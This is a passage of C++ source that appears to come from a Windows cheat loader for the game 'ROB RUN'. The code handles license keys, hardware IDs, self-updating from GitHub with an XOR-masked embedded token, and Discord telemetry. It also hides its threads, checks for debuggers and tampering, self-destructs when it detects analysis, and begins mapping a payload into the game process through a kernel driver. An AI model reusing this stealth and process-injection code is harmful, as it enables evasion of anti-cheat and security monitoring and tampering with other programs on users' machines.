    wcscat_s(path, _countof(path), SLTN_WSTR(L"\\sltn_key.dpapi"));
    if (!g_opts.remember_key || !raw_key || !raw_key[0]) {
        DeleteFileW(path);
        return;
    }
    DATA_BLOB in{ (DWORD)strlen(raw_key) + 1, (BYTE*)raw_key };
    DATA_BLOB out{};
    if (CryptProtectData(&in, SLTN_WSTR(L"SLTN"), NULL, NULL, NULL, CRYPTPROTECT_UI_FORBIDDEN, &out)) {
        HANDLE f = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (f != INVALID_HANDLE_VALUE) {
            DWORD w = 0;
            WriteFile(f, out.pbData, out.cbData, &w, NULL);
            CloseHandle(f);
        }
        LocalFree(out.pbData);
    }
}

static void dpapi_load_key(char* dst, size_t cap) {
    if (!dst || !cap || !g_opts.remember_key) return;
    wchar_t path[MAX_PATH]{};
    loader_cache_dir(path, _countof(path));
    if (!path[0]) return;
    wcscat_s(path, _countof(path), SLTN_WSTR(L"\\sltn_key.dpapi"));
    HANDLE f = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (f == INVALID_HANDLE_VALUE) return;
    BYTE buf[1024]{};
    DWORD got = 0;
    if (ReadFile(f, buf, sizeof(buf), &got, NULL) && got > 0) {
        DATA_BLOB in{ got, buf };
        DATA_BLOB out{};
        if (CryptUnprotectData(&in, NULL, NULL, NULL, NULL, CRYPTPROTECT_UI_FORBIDDEN, &out)) {
            if (out.pbData && out.cbData > 0) {
                size_t copy = out.cbData < cap - 1 ? out.cbData : cap - 1;
                memcpy(dst, out.pbData, copy);
                dst[copy] = 0;
                sltn_secure_wipe(out.pbData, out.cbData);
            }
            LocalFree(out.pbData);
        }
    }
    CloseHandle(f);
    sltn_secure_wipe(buf, sizeof(buf));
}

static bool is_process_elevated(void) {
    HANDLE tok = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return false;
    TOKEN_ELEVATION elev{};
    DWORD sz = sizeof(elev);
    bool ok = GetTokenInformation(tok, TokenElevation, &elev, sz, &sz) && elev.TokenIsElevated != 0;
    CloseHandle(tok);
    return ok;
}

static DWORD find_game_pid_readonly(void) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);
    DWORD pid = 0;
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, L"ROB RUN.exe") == 0) { pid = pe.th32ProcessID; break; }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

static void refresh_preflight_sync(void) {
    uint32_t ver = 0, slots = 0;
    uint64_t bytes = 0;
    const bool vok = inspect_vault_prefer_disk(&ver, &slots, &bytes);
    const DWORD pid = find_game_pid_readonly();
    const bool elev = is_process_elevated();
    const bool drv = rr_drv_probe() != 0;
    const bool clean = sltn_debugger_detected() == 0;
    char hwid[80] = {};
    sltn_compute_hwid(NULL, hwid, sizeof(hwid));

    ensure_loader_locks();
    EnterCriticalSection(&g_pf_cs);
    g_pf.probed = true;
    g_pf.game_pid = pid;
    g_pf.is_admin = elev;
    g_pf.driver_ready = drv;
    g_pf.vault_ok = vok;
    g_pf.vault_ver = ver;
    g_pf.vault_slots = slots;
    g_pf.vault_bytes = bytes;
    g_pf.env_clean = clean;
    if (hwid[0]) _snprintf_s(g_pf.hwid_full, sizeof(g_pf.hwid_full), _TRUNCATE, "%s", hwid);
    LeaveCriticalSection(&g_pf_cs);
}

static bool validate_staged_payload(const wchar_t* path, const char* canon_name,
                                    const char* expected_sha, uint64_t expected_size) {
    char got_sha[65]{};
    uint64_t got_size = 0;
    if (!sha256_file_hex(path, got_sha, &got_size) || got_size != expected_size ||
        _stricmp(got_sha, expected_sha) != 0)
        return false;
    HANDLE f = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (f == INVALID_HANDLE_VALUE) return false;
    uint8_t hdr[0x400]{};
    DWORD n = 0;
    ReadFile(f, hdr, sizeof(hdr), &n, NULL);
    CloseHandle(f);
    if (_stricmp(canon_name, "solute.pak") == 0) {
        return n >= 4 && *(const uint32_t*)hdr == SLTN_MAGIC;
    }
    if (n < sizeof(IMAGE_DOS_HEADER) + sizeof(IMAGE_NT_HEADERS64)) return false;
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(hdr);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0 ||
        (DWORD)dos->e_lfanew + sizeof(IMAGE_NT_HEADERS64) > n) return false;
    const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(hdr + dos->e_lfanew);
    return nt->Signature == IMAGE_NT_SIGNATURE && nt->FileHeader.Machine == IMAGE_FILE_MACHINE_AMD64;
}

static bool build_github_auth_header_w(const wchar_t* host, wchar_t hdr[320]) {
    hdr[0] = 0;
    if (!is_static_git_host_w(host) || kSltnGhTokLen == 0 || kSltnGhTokLen > 240)
        return false;
    char tok[256]{};
    for (uint32_t i = 0; i < kSltnGhTokLen; ++i) {
        tok[i] = (char)(kSltnGhTokMasked[i] ^
                        ((kSltnGhTokMask >> ((i & 7u) * 8u)) & 0xFFu) ^
                        (uint8_t)(i * 0x5Du + 0x13u));
    }
    tok[kSltnGhTokLen] = 0;
    wchar_t tok_w[256]{};
    MultiByteToWideChar(CP_UTF8, 0, tok, -1, tok_w, _countof(tok_w));
    sltn_secure_wipe(tok, sizeof(tok));
    _snwprintf_s(hdr, 320, _TRUNCATE, L"Authorization: Bearer %s\r\n", tok_w);
    sltn_secure_wipe(tok_w, sizeof(tok_w));
    return hdr[0] != 0;
}

static bool http_download_to_file(HINTERNET con, const wchar_t* host, const wchar_t* base_path, DWORD flags,
                                  const char* fname_a, const wchar_t* dst_path) {
    wchar_t fname_w[64]{};
    MultiByteToWideChar(CP_UTF8, 0, fname_a, -1, fname_w, _countof(fname_w));
    wchar_t req_path[384]{};
    if (is_static_git_host_w(host)) {
        _snwprintf_s(req_path, _countof(req_path), _TRUNCATE,
                     SLTN_WSTR(L"%s/api/download/%s?cb=%llu"), base_path, fname_w, (unsigned long long)GetTickCount64());
    } else {
        _snwprintf_s(req_path, _countof(req_path), _TRUNCATE, SLTN_WSTR(L"%s/api/download/%s"), base_path, fname_w);
    }

    HINTERNET req = WinHttpOpenRequest(con, L"GET", req_path, NULL, WINHTTP_NO_REFERER,
                                       WINHTTP_DEFAULT_ACCEPT_TYPES, flags | WINHTTP_FLAG_REFRESH);
    if (!req) return false;
    wchar_t hdrs[384]{};
    wchar_t auth_hdr[320]{};
    const bool has_auth = build_github_auth_header_w(host, auth_hdr);
    if (has_auth)
        _snwprintf_s(hdrs, _countof(hdrs), _TRUNCATE, L"%sCache-Control: no-cache\r\n", auth_hdr);
    else
        _snwprintf_s(hdrs, _countof(hdrs), _TRUNCATE, L"Cache-Control: no-cache\r\n");
    sltn_secure_wipe(auth_hdr, sizeof(auth_hdr));
    bool ok = false;
    const BOOL sent = WinHttpSendRequest(req, hdrs, (DWORD)-1, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    sltn_secure_wipe(hdrs, sizeof(hdrs));
    if (sent && WinHttpReceiveResponse(req, NULL)) {
        DWORD status_code = 0, sc_sz = sizeof(status_code);
        WinHttpQueryHeaders(req, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                            NULL, &status_code, &sc_sz, NULL);
        if (status_code == 200) {
            HANDLE wf = CreateFileW(dst_path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
            if (wf != INVALID_HANDLE_VALUE) {
                ok = true;
                DWORD avail = 0;
                uint8_t buf[16384]{};
                while (WinHttpQueryDataAvailable(req, &avail) && avail > 0) {
                    DWORD to_read = (avail < sizeof(buf)) ? avail : (DWORD)sizeof(buf);
                    DWORD got = 0;
                    if (!WinHttpReadData(req, buf, to_read, &got) || got == 0) break;
                    DWORD wr = 0;
                    if (!WriteFile(wf, buf, got, &wr, NULL) || wr != got) { ok = false; break; }
                }
                CloseHandle(wf);
                if (!ok) DeleteFileW(dst_path);
            }
        }
    }
    WinHttpCloseHandle(req);
    return ok;
}

static void resolve_raw_github_branch_sha_w(HINTERNET ses, const wchar_t* host, wchar_t base_path[256]) {
    if (!ses || !host || _wcsicmp(host, L"raw.githubusercontent.com") != 0) return;
    /* Expected base_path: "/<owner>/<repo>/<branch>" */
    const wchar_t* p = base_path;
    if (*p == L'/') ++p;
    const wchar_t* s1 = wcschr(p, L'/');
    const wchar_t* s2 = s1 ? wcschr(s1 + 1, L'/') : nullptr;
    if (!s1 || !s2 || !s2[1] || wcschr(s2 + 1, L'/')) return;

    wchar_t owner[96]{}, repo[96]{}, branch[64]{};
    const size_t olen = (size_t)(s1 - p), rlen = (size_t)(s2 - (s1 + 1)), blen = wcslen(s2 + 1);
    if (!olen || !rlen || !blen || olen >= _countof(owner) || rlen >= _countof(repo) || blen >= _countof(branch))
        return;
    wcsncpy_s(owner, p, olen);
    wcsncpy_s(repo, s1 + 1, rlen);
    wcsncpy_s(branch, s2 + 1, blen);

    /* Skip if branch is already a 40-char commit SHA */
    if (blen == 40) {
        bool all_hex = true;
        for (size_t i = 0; i < 40; ++i) {
            wchar_t c = branch[i];
            if (!((c >= L'0' && c <= L'9') || (c >= L'a' && c <= L'f') || (c >= L'A' && c <= L'F'))) {
                all_hex = false;
                break;
            }
        }
        if (all_hex) return;
    }

    /* Resolve via github.com smart HTTP git-upload-pack first (zero IP rate limit) */
    bool resolved = false;
    HINTERNET git_con = WinHttpConnect(ses, L"github.com", INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (git_con) {
        wchar_t info_path[288]{};
        _snwprintf_s(info_path, _countof(info_path), _TRUNCATE,
                     L"/%s/%s.git/info/refs?service=git-upload-pack", owner, repo);
        HINTERNET greq = WinHttpOpenRequest(git_con, L"GET", info_path, NULL, WINHTTP_NO_REFERER,
                                            WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE | WINHTTP_FLAG_REFRESH);
        if (greq) {
            if (WinHttpSendRequest(greq, L"User-Agent: git/2.40\r\nCache-Control: no-cache\r\n", (DWORD)-1,
                                   WINHTTP_NO_REQUEST_DATA, 0, 0, 0) &&
                WinHttpReceiveResponse(greq, NULL)) {
                DWORD gsc = 0, gsc_sz = sizeof(gsc);
                WinHttpQueryHeaders(greq, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, NULL, &gsc, &gsc_sz, NULL);
                if (gsc == 200) {
                    char buf[8192]{};
                    DWORD tot = 0, avail = 0;
                    while (WinHttpQueryDataAvailable(greq, &avail) && avail > 0 && tot + 1 < sizeof(buf)) {
                        DWORD to_rd = (avail < sizeof(buf) - 1 - tot) ? avail : (DWORD)(sizeof(buf) - 1 - tot);
                        DWORD g = 0;
                        if (!WinHttpReadData(greq, buf + tot, to_rd, &g) || g == 0) break;
                        tot += g;
                    }
                    buf[tot] = 0;
                    char ref_pat[96]{}, br_a[64]{};
                    WideCharToMultiByte(CP_UTF8, 0, branch, -1, br_a, sizeof(br_a), NULL, NULL);
                    _snprintf_s(ref_pat, sizeof(ref_pat), _TRUNCATE, " refs/heads/%s", br_a);
                    const char* hit = strstr(buf, ref_pat);
                    if (hit && (size_t)(hit - buf) >= 40) {
                        const char* sha = hit - 40;
                        bool ok_hex = true;
                        for (int i = 0; i < 40; ++i) {
                            char c = sha[i];
                            if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F'))) {
                                ok_hex = false; break;
                            }
                        }
                        if (ok_hex) {
                            char sha41[41]{};
                            memcpy(sha41, sha, 40);
                            wchar_t sha_w[48]{};
                            MultiByteToWideChar(CP_UTF8, 0, sha41, -1, sha_w, _countof(sha_w));
                            _snwprintf_s(base_path, 256, _TRUNCATE, L"/%s/%s/%s", owner, repo, sha_w);
                            resolved = true;
                        }
                    }
                }
            }
            WinHttpCloseHandle(greq);
        }
        WinHttpCloseHandle(git_con);
    }
    if (resolved) return;

    HINTERNET api_con = WinHttpConnect(ses, L"api.github.com", INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!api_con) return;
    wchar_t api_path[288]{};
    _snwprintf_s(api_path, _countof(api_path), _TRUNCATE, L"/repos/%s/%s/commits/%s", owner, repo, branch);
    HINTERNET req = WinHttpOpenRequest(api_con, L"GET", api_path, NULL, WINHTTP_NO_REFERER,
                                       WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE | WINHTTP_FLAG_REFRESH);
    if (req) {
        wchar_t hdrs[448]{};
        wchar_t auth_hdr[320]{};
        const bool has_auth = build_github_auth_header_w(L"github.com", auth_hdr);
        _snwprintf_s(hdrs, _countof(hdrs), _TRUNCATE,
                     SLTN_WSTR(L"%sAccept: application/vnd.github.sha\r\nUser-Agent: Mozilla/5.0\r\nCache-Control: no-cache\r\n"),
                     has_auth ? auth_hdr : L"");
        sltn_secure_wipe(auth_hdr, sizeof(auth_hdr));
        const BOOL sent = WinHttpSendRequest(req, hdrs, (DWORD)-1, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
        sltn_secure_wipe(hdrs, sizeof(hdrs));
        if (sent && WinHttpReceiveResponse(req, NULL)) {
            DWORD sc = 0, sc_sz = sizeof(sc);
            WinHttpQueryHeaders(req, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, NULL, &sc, &sc_sz, NULL);
            if (sc == 200) {
                char sha[64]{};
                DWORD got = 0;
                if (WinHttpReadData(req, sha, 48, &got) && got >= 40) {
                    sha[40] = 0;
                    bool ok_hex = true;
                    for (int i = 0; i < 40; ++i) {
                        char c = sha[i];
                        if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F'))) {
                            ok_hex = false;
                            break;
                        }
                    }
                    if (ok_hex) {
                        wchar_t sha_w[48]{};
                        MultiByteToWideChar(CP_UTF8, 0, sha, -1, sha_w, _countof(sha_w));
                        _snwprintf_s(base_path, 256, _TRUNCATE, L"/%s/%s/%s", owner, repo, sha_w);
                    }
                }
            }
        }
        WinHttpCloseHandle(req);
    }
    WinHttpCloseHandle(api_con);
}

static void set_update_status(const char* msg) {
    ensure_loader_locks();
    EnterCriticalSection(&g_pf_cs);
    _snprintf_s(g_pf.update_status, sizeof(g_pf.update_status), _TRUNCATE, "%s", msg ? msg : "");
    LeaveCriticalSection(&g_pf_cs);
}

static bool run_auto_update_from_url(const wchar_t* url_w, bool allow_self_restart, const char** out_status) {
    if (out_status) *out_status = "Offline / Local";
    URL_COMPONENTSW uc{};
    wchar_t host[256] = {}, base_path[256] = {};
    uc.dwStructSize = sizeof(uc);
    uc.lpszHostName = host;
    uc.dwHostNameLength = _countof(host);
    uc.lpszUrlPath = base_path;
    uc.dwUrlPathLength = _countof(base_path);
    if (!url_w || !url_w[0] || !WinHttpCrackUrl(url_w, 0, 0, &uc) || !host[0]) {
        return false;
    }
    size_t blen = wcslen(base_path);
    while (blen > 0 && base_path[blen - 1] == L'/') base_path[--blen] = 0;

    HINTERNET ses = WinHttpOpen(SLTN_WSTR(L"Mozilla/5.0"), WINHTTP_ACCESS_TYPE_NO_PROXY, NULL, NULL, 0);
    if (!ses) return false;
    WinHttpSetTimeouts(ses, 2500, 3500, 8000, 180000);
    resolve_raw_github_branch_sha_w(ses, host, base_path);
    HINTERNET con = WinHttpConnect(ses, host, uc.nPort, 0);
    if (!con) { WinHttpCloseHandle(ses); return false; }

    DWORD flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
    wchar_t req_path[384]{};
    if (is_static_git_host_w(host)) {
        _snwprintf_s(req_path, _countof(req_path), _TRUNCATE,
                     SLTN_WSTR(L"%s/api/version?cb=%llu"), base_path, (unsigned long long)GetTickCount64());
    } else {
        _snwprintf_s(req_path, _countof(req_path), _TRUNCATE, SLTN_WSTR(L"%s/api/version"), base_path);
    }
    HINTERNET req = WinHttpOpenRequest(con, L"GET", req_path, NULL, WINHTTP_NO_REFERER,
                                       WINHTTP_DEFAULT_ACCEPT_TYPES, flags | WINHTTP_FLAG_REFRESH);
    char resp[4096]{};
    DWORD rtot = 0;
    if (req) {
        wchar_t hdrs[384]{};
        wchar_t auth_hdr[320]{};
        const bool has_auth = build_github_auth_header_w(host, auth_hdr);
        if (has_auth)
            _snwprintf_s(hdrs, _countof(hdrs), _TRUNCATE, L"%sCache-Control: no-cache\r\n", auth_hdr);
        else
            _snwprintf_s(hdrs, _countof(hdrs), _TRUNCATE, L"Cache-Control: no-cache\r\n");
        const BOOL sent = WinHttpSendRequest(req, hdrs, (DWORD)-1, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
        sltn_secure_wipe(auth_hdr, sizeof(auth_hdr));
        sltn_secure_wipe(hdrs, sizeof(hdrs));
        if (sent && WinHttpReceiveResponse(req, NULL)) {
            sync_http_server_date(req);
            DWORD status_code = 0, sc_sz = sizeof(status_code);
            WinHttpQueryHeaders(req, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                NULL, &status_code, &sc_sz, NULL);
            if (status_code == 200) {
                DWORD avail = 0;
                while (WinHttpQueryDataAvailable(req, &avail) && avail > 0 && rtot + 1 < sizeof(resp)) {
                    DWORD to_read = (avail < sizeof(resp) - 1 - rtot) ? avail : (DWORD)(sizeof(resp) - 1 - rtot);
                    DWORD got = 0;
                    if (!WinHttpReadData(req, resp + rtot, to_read, &got) || got == 0) break;
                    rtot += got;
                }
                resp[rtot] = 0;
            }
        }
        WinHttpCloseHandle(req);
    }

    char canonical[1536]{}, sig_hex[160]{};
    if (!extract_json_str_field(resp, "canonical", canonical, sizeof(canonical)) ||
        !extract_json_str_field(resp, "sig", sig_hex, sizeof(sig_hex)) ||
        !sltn_verify_ecdsa_hex(canonical, strlen(canonical), sig_hex)) {
        if (out_status) *out_status = rtot > 0 ? "Local build" : "Offline / Local";
        WinHttpCloseHandle(con);
        WinHttpCloseHandle(ses);
        return false;
    }

    wchar_t self_exe[MAX_PATH]{}, dir[MAX_PATH]{};
    GetModuleFileNameW(NULL, self_exe, _countof(self_exe));
    wcsncpy_s(dir, _countof(dir), self_exe, _TRUNCATE);
    wchar_t* slash = wcsrchr(dir, L'\\');
    if (slash) slash[1] = 0;

    char self_upd_sha[65]{};
    uint64_t self_upd_sz = 0;
    bool self_needs_update = false;
    bool updated_any = false;

    const char* cur = strstr(canonical, "|");
    while (cur && *cur == '|') {
        ++cur;
        const char* sep1 = strchr(cur, ':');
        const char* sep2 = sep1 ? strchr(sep1 + 1, ':') : nullptr;
        const char* next = sep2 ? strchr(sep2 + 1, '|') : nullptr;
        if (!sep1 || !sep2) break;

        char fname[64]{}, want_sha[65]{}, sz_str[32]{};
        size_t nlen = (size_t)(sep1 - cur);
        size_t slen = (size_t)(sep2 - (sep1 + 1));
        size_t dlen = next ? (size_t)(next - (sep2 + 1)) : strlen(sep2 + 1);
        if (nlen < sizeof(fname) && slen == 64 && dlen < sizeof(sz_str)) {
            memcpy(fname, cur, nlen); fname[nlen] = 0;
            memcpy(want_sha, sep1 + 1, 64); want_sha[64] = 0;
            memcpy(sz_str, sep2 + 1, dlen); sz_str[dlen] = 0;
            uint64_t want_sz = _strtoui64(sz_str, nullptr, 10);

            const bool is_self = (_stricmp(fname, "InternalHost.exe") == 0);
            wchar_t fname_w[64]{}, target_w[MAX_PATH]{}, tmp_w[MAX_PATH]{};
            MultiByteToWideChar(CP_UTF8, 0, fname, -1, fname_w, _countof(fname_w));
            if (is_self) wcsncpy_s(target_w, _countof(target_w), self_exe, _TRUNCATE);
            else _snwprintf_s(target_w, _countof(target_w), _TRUNCATE, L"%s%s", dir, fname_w);

            char cur_sha[65]{};
            uint64_t cur_sz = 0;
            const bool have_cur = sha256_file_hex(target_w, cur_sha, &cur_sz);
            if (!have_cur && !is_self) {
                cur = next;
                continue;
            }
            if (want_sz > 0 && (!have_cur || cur_sz != want_sz || _stricmp(cur_sha, want_sha) != 0)) {
                if (is_self) {
                    memcpy(self_upd_sha, want_sha, 65);
                    self_upd_sz = want_sz;
                    self_needs_update = true;
                } else {
                    _snwprintf_s(tmp_w, _countof(tmp_w), _TRUNCATE, L"%s%s.upd", dir, fname_w);
                    if (http_download_to_file(con, host, base_path, flags, fname, tmp_w)) {
                        if (validate_staged_payload(tmp_w, fname, want_sha, want_sz)) {
                            if (MoveFileExW(tmp_w, target_w, MOVEFILE_REPLACE_EXISTING)) {
                                updated_any = true;
                            } else {
                                DeleteFileW(tmp_w);
                            }
                        } else {
                            DeleteFileW(tmp_w);
                        }
                    }
                }
            }
        }
        cur = next;
    }

    if (self_needs_update && allow_self_restart && loader_can_self_restart()) {
        set_update_status("Downloading update...");
        wchar_t self_w[MAX_PATH]{}, new_w[MAX_PATH]{}, old_w[MAX_PATH]{};
        GetModuleFileNameW(NULL, self_w, _countof(self_w));
        _snwprintf_s(new_w, _countof(new_w), _TRUNCATE, L"%s.new", self_w);
        _snwprintf_s(old_w, _countof(old_w), _TRUNCATE, L"%s.old", self_w);
        bool dl_ok = http_download_to_file(con, host, base_path, flags, "InternalHost.exe", new_w) &&
                     validate_staged_payload(new_w, "InternalHost.exe", self_upd_sha, self_upd_sz);
        if (!dl_ok) {
            DeleteFileW(new_w);
            Sleep(250);
            dl_ok = http_download_to_file(con, host, base_path, flags, "InternalHost.exe", new_w) &&
                    validate_staged_payload(new_w, "InternalHost.exe", self_upd_sha, self_upd_sz);
        }
        if (dl_ok) {
            DeleteFileW(old_w);
            bool moved_old = false;
            for (int attempt = 0; attempt < 3; ++attempt) {
                if (MoveFileExW(self_w, old_w, MOVEFILE_REPLACE_EXISTING)) { moved_old = true; break; }
                Sleep(150);
            }
            if (moved_old) {
                if (MoveFileExW(new_w, self_w, MOVEFILE_REPLACE_EXISTING)) {
                    char new_tag[24]{};
                    _snprintf_s(new_tag, sizeof(new_tag), _TRUNCATE, "New: %.8s", self_upd_sha);
                    send_discord_loader_embed(SLTN_STR("Loader Auto-Updated"), 5763719, SLTN_STR("Self-Update Applied"),
                                              "", "", new_tag, SLTN_STR("Restarting"), true, false);
                    STARTUPINFOW si{}; si.cb = sizeof(si);
                    PROCESS_INFORMATION pi{};
                    LPWSTR cmd = GetCommandLineW();
                    wchar_t cmd_copy[1024]{};
                    if (cmd) wcsncpy_s(cmd_copy, _countof(cmd_copy), cmd, _TRUNCATE);
                    if (CreateProcessW(self_w, cmd ? cmd_copy : NULL, NULL, NULL, FALSE, 0, NULL, dir, &si, &pi)) {
                        CloseHandle(pi.hThread);
                        CloseHandle(pi.hProcess);
                        WinHttpCloseHandle(con);
                        WinHttpCloseHandle(ses);
                        ExitProcess(0);
                    }
                }
                MoveFileExW(old_w, self_w, MOVEFILE_REPLACE_EXISTING);
            }
        }
        DeleteFileW(new_w);
        if (out_status) *out_status = "Update failed";
        WinHttpCloseHandle(con);
        WinHttpCloseHandle(ses);
        return false;
    }

    WinHttpCloseHandle(con);
    WinHttpCloseHandle(ses);

    if (out_status) *out_status = updated_any ? "Updated package" : (self_needs_update ? "Update pending" : "Up to date");
    return true;
}

static void run_auto_update_check(bool allow_self_restart) {
    set_update_status("Checking...");
    wchar_t upd_url[512]{}, srv_url[512]{};
    load_update_url_w(upd_url);
    const char* st = "Offline / Local";
    if (run_auto_update_from_url(upd_url, allow_self_restart, &st)) {
        set_update_status(st);
        return;
    }
    load_server_url_w(srv_url);
    if (srv_url[0] && _wcsicmp(srv_url, upd_url) != 0) {
        const char* st2 = st;
        if (run_auto_update_from_url(srv_url, allow_self_restart, &st2)) {
            set_update_status(st2);
            return;
        }
        st = st2;
    }
    set_update_status(st);
}

static volatile LONG g_upd_busy = 0;
static DWORD WINAPI update_check_worker(LPVOID) {
    sltn_hide_current_thread();
    run_auto_update_check(true);
    refresh_preflight_sync();
    InterlockedExchange(&g_upd_busy, 0);
    return 0;
}

static void trigger_update_check_async(void) {
    if (InterlockedCompareExchange(&g_upd_busy, 1, 0) != 0) return;
    HANDLE th = CreateThread(NULL, 0, update_check_worker, NULL, 0, NULL);
    if (th) CloseHandle(th);
    else InterlockedExchange(&g_upd_busy, 0);
}

static DWORD WINAPI preflight_worker(LPVOID) {
    sltn_hide_current_thread();
    refresh_preflight_sync();
    telemetry_post_status("", "", "Opened Loader", NULL, 0);
    InterlockedExchange(&g_pf_busy, 0);
    return 0;
}

static void trigger_preflight_async(void) {
    if (InterlockedCompareExchange(&g_pf_busy, 1, 0) != 0) return;
    HANDLE th = CreateThread(NULL, 0, preflight_worker, NULL, 0, NULL);
    if (th) CloseHandle(th);
    else InterlockedExchange(&g_pf_busy, 0);
}

static void make_masked_key_tag(const char* raw_key, char* out, size_t cap) {
    if (!out || cap == 0) return;
    out[0] = 0;
    char norm[128] = {};
    if (!sltn_normalize_key(raw_key, norm, sizeof(norm))) return;
    size_t len = strlen(norm);
    if (len >= 4) _snprintf_s(out, cap, _TRUNCATE, SLTN_STR("SLTN-...-%s"), norm + len - 4);
    else _snprintf_s(out, cap, _TRUNCATE, "%s", norm);
    sltn_secure_wipe(norm, sizeof(norm));
}

static DWORD WINAPI open_ping_worker(LPVOID) {
    telemetry_post_status("", "", "Opened Loader", NULL, 0);
    return 0;
}

static int wait_for_game_ready(DWORD timeout_ms) {
    const ULONGLONG deadline = GetTickCount64() + timeout_ms;
    while (GetTickCount64() < deadline) {
        if (!g_rr_pid || rr_process_visible(g_rr_pid) == 0) {
            if (!rr_attach(kExeName)) {
                Sleep(400);
                continue;
            }
            rr_status("Attached to %s (PID %u).", kExeName, g_rr_pid);
        }
        if (find_game_window(g_rr_pid) != NULL) return 1;
        Sleep(400);
    }
    return 0;
}

static int map_into_attached_pid(const SltnUnlockedPayload* payload, char* err_out, size_t err_cap) {
#ifdef _M_AMD64
    const uint8_t* peb_inline = (const uint8_t*)__readgsqword(0x60);
    const bool peb_dirty = (peb_inline && (peb_inline[2] != 0 || (*(const uint32_t*)(peb_inline + 0xBC) & 0x70u) != 0));
#else
    const bool peb_dirty = false;
#endif
    if (peb_dirty || !sltn_verify_self_integrity() || sltn_debugger_detected()) {
        if (peb_dirty) sltn_set_tamper_reason("Inline PEB Check (Map)");
        self_destruct_and_vanish("", "Pre-Map Check", true);
        if (err_out && err_cap) _snprintf_s(err_out, err_cap, _TRUNCATE, "Blocked: analysis tool or tamper detected.");
        return 5;
    }

    wchar_t drv_path[MAX_PATH] = {};
    default_driver_path(drv_path, _countof(drv_path));

    init_dxgi_hint();
    rr_kmap_set_session_hint(payload->expiry_unix, payload->label);

    /* Pass server URL strictly in memory via image data patch and remove any
     * legacy %LOCALAPPDATA%\D3DCache\srv file on disk. */
    {
        wchar_t mon_w[512]{};
        load_server_url_w(mon_w);
        char url_a[200] = {};
        WideCharToMultiByte(CP_UTF8, 0, mon_w, -1, url_a, sizeof(url_a), NULL, NULL);
        if (strstr(url_a, ".github.io") == NULL && strstr(url_a, "raw.githubusercontent.com") == NULL)
            rr_kmap_set_monitor_url(url_a);

        SltnDeviceTelemetry m_tel{};
        get_cached_device_telemetry(&m_tel);
        ensure_loader_locks();
        EnterCriticalSection(&g_pf_cs);
        const char* eff_dc_id = g_srv_dc_id[0] ? g_srv_dc_id : m_tel.dc_id;
        const char* eff_dc_usr = g_srv_dc_user[0] ? g_srv_dc_user : m_tel.dc_user;
        rr_kmap_set_monitor_ctx(eff_dc_id, eff_dc_usr, g_srv_key_tag, m_tel.anchor, m_tel.hw_fp, g_srv_sess_tok);
        LeaveCriticalSection(&g_pf_cs);

        wchar_t legacy_srv[MAX_PATH] = {};
        DWORD sd = GetEnvironmentVariableW(L"LOCALAPPDATA", legacy_srv, _countof(legacy_srv));
        if (sd > 0 && sd + 32 < _countof(legacy_srv)) {
            wcscat_s(legacy_srv, _countof(legacy_srv), L"\\D3DCache\\srv");
            SetFileAttributesW(legacy_srv, FILE_ATTRIBUTE_NORMAL);
            DeleteFileW(legacy_srv);
        }
    }

    auto write_boot_trace = [](bool reset, const char* fmt, ...) {
        char dbg[8] = {};
        if (GetEnvironmentVariableA("RR_LOG", dbg, (DWORD)sizeof(dbg)) == 0) return;
        char path[MAX_PATH] = {};
        DWORD n = GetEnvironmentVariableA("LOCALAPPDATA", path, (DWORD)sizeof(path));
        if (!n || n + 32 >= (DWORD)sizeof(path)) return;
        strcat_s(path, sizeof(path), "\\D3DCache");
        CreateDirectoryA(path, NULL);
        strcat_s(path, sizeof(path), "\\boot_trace.log");
        HANDLE bf = CreateFileA(path, reset ? GENERIC_WRITE : FILE_APPEND_DATA, FILE_SHARE_READ, NULL,
                                reset ? CREATE_ALWAYS : OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (bf == INVALID_HANDLE_VALUE) return;
        char line[320] = {};
        va_list ap;
        va_start(ap, fmt);
        _vsnprintf_s(line, sizeof(line), _TRUNCATE, fmt, ap);
        va_end(ap);
        DWORD w = 0;
        WriteFile(bf, line, (DWORD)strlen(line), &w, NULL);
        CloseHandle(bf);
    };

    RR_MAP_RESULT res{};
    char err[512] = {};
    rr_status("Attaching to PID %u...", g_rr_pid);
    write_boot_trace(true, "loader: kmap start pid=%u size=%zu\r\n", g_rr_pid, payload->size);
